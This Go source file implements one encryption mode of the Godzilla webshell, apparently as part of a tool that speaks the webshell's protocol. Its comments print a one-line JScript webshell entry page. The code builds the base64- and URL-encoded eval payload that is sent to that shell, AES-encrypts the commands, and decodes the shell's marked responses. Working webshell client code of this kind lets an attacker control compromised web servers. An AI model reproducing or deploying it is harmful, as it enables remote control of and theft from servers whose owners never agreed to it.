package codec

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"net/url"
	"strings"

	"xuantong/webshelllistener/engines/godzilla/assets"
)

// CSharpEval 对应 shells/cryptions/cshapAes/CSharpEvalAesBase64.java
//
// 入口页是 JScript：`<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>`
// 真正的 shell 由客户端每次带过去（base64 后套 eval(...) 再两层 URL 编码）。
//
//	body   = pass=<evalContent>&<secretKey>=urlencode(base64(AES(plain)))
//	marker = md5(secretKey + key16) 的 16/16 位，大写
type CSharpEval struct {
	pass      string
	secretKey string
	key       []byte
	evalBody  string
}

// NewCSharpEval 构造 CSHAP_EVAL_AES_BASE64。
func NewCSharpEval(pass, secretKey string) CSharpEval {
	c := CSharpEval{pass: pass, secretKey: secretKey, key: []byte(key16(secretKey))}
	c.evalBody = buildCSharpEvalContent(secretKey, string(c.key))
	return c
}

// buildCSharpEvalContent 复刻 generateEvalContent()：
// eval.bin 替换 {secretKey}/{pass} → base64 → urlencode → 套 eval(...) → 再 urlencode。
func buildCSharpEvalContent(secretKey, key string) string {
	code := string(assets.CSharpEvalCodeTemplate())
	code = strings.ReplaceAll(code, "{secretKey}", key)
	code = strings.ReplaceAll(code, "{pass}", secretKey)

	b64 := base64.StdEncoding.EncodeToString([]byte(code))
	inner := "eval(System.Text.Encoding.Default.GetString(System.Convert.FromBase64String(HttpUtility.UrlDecode('" +
		url.QueryEscape(b64) + "'))),'unsafe');"
	return url.QueryEscape(inner)
}

func (c CSharpEval) Name() string        { return "CSHAP_EVAL_AES_BASE64" }
func (c CSharpEval) Wraps() bool         { return true }
func (c CSharpEval) ContentType() string { return "application/x-www-form-urlencoded" }

func (c CSharpEval) Encode(plain []byte) ([]byte, error) {
	b, err := aes.NewCipher(c.key)
	if err != nil {
		return nil, err
	}
	pt := pkcs5Pad(plain, b.BlockSize())
	ct := make([]byte, len(pt))
	cipher.NewCBCEncrypter(b, c.key).CryptBlocks(ct, pt)

	body := c.pass + "=" + c.evalBody + "&" + c.secretKey + "=" +
		url.QueryEscape(base64.StdEncoding.EncodeToString(ct))
	return []byte(body), nil
}

func (c CSharpEval) Decode(resp []byte) ([]byte, error) {
	// 标记基于 md5(secretKey + key16)（不是 pass），大小写与补零都走 middleAny 兼容
	mid, err := middleAny(resp, c.secretKey, string(c.key), true)
	if err != nil {
		return nil, err
	}
	raw, err := decodeBase64Tolerant(string(mid))
	if err != nil {
		return nil, err
	}
	return decryptCBC(c.key, raw)
}
